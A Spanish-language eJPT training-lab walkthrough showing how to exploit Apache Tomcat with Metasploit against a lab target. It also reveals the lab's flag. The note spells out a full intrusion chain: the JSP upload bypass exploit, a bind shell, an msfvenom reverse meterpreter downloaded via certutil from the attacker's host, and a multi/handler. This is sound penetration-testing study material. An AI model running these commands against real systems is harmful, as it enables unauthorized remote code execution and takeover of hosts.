---
title: "Tomcat - Explotación con MSF"
aliases:
  - "Tomcat - MSF Exploit"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 Tomcat - Explotación con MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1

> [!example] 🔬 [Windows: Java Web Server](https://attackdefense.com/challengedetails?cid=1948)
> - IP objetivo: `10.2.24.113`
> - Explotar el objetivo con el módulo adecuado de Metasploit Framework
> - [Apache Tomcat < 9.0.1 (Beta) / < 8.5.23 / < 8.0.47 / < 7.0.8 - JSP Upload Bypass / Remote Code Execution](https://www.exploit-db.com/exploits/42966)

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.24.113
setg RHOST 10.2.24.113
workspace -a TOMCAT
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sS -sV -O 10.2.24.113
```

![db_nmap -sS -sV -O 10.2.24.113](assets/image-20230416120211695.png)

- Acceder a Tomcat desde un navegador
  - `http://10.2.24.113:8080/`

```bash
services
search type:exploit tomcat_jsp
use exploit/multi/http/tomcat_jsp_upload_bypass
info
# Description:
#  This module uploads a jsp payload and executes it.
check
run
```

- O utilizar un *payload* específico

```bash
set payload java/jsp_shell_bind_tcp
options
set SHELL cmd
run
```

- Se obtiene una sesión de shell CMD

```bash
cd /
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `92d60a06d0ea2179c9a8c442c0bd0bc0`
>
> ![](assets/image-20230416121023113.png)

- Obtener una sesión de `Meterpreter`

```bash
background
sessions
```

- Generar un *payload* `meterpreter` para Windows. Abrir una nueva pestaña de terminal

```bash
ip -br -c a

msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.18.2 LPORT=1234 -f exe > meterpreter.exe
```

```bash
sudo python3 -m http.server 80
```

- En la primera pestaña de `msfconsole`

```bash
sessions
sessions 2

certutil -urlcache -f http://10.10.18.2/meterpreter.exe meterpreter.exe
```

- Detener el servidor web de Python y configurar el *handler* en la segunda pestaña

```bash
vim handler.rc
# Insert the following lines

use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.18.2
set LPORT 1234
run

# Save it and exit
```

```bash
msfconsole -r handler.rc
```

- Ejecutar `meterpreter.exe` en el sistema objetivo

```bash
.\meterpreter.exe
```

- Se abrirá una sesión de *reverse* `Meterpreter`.

------
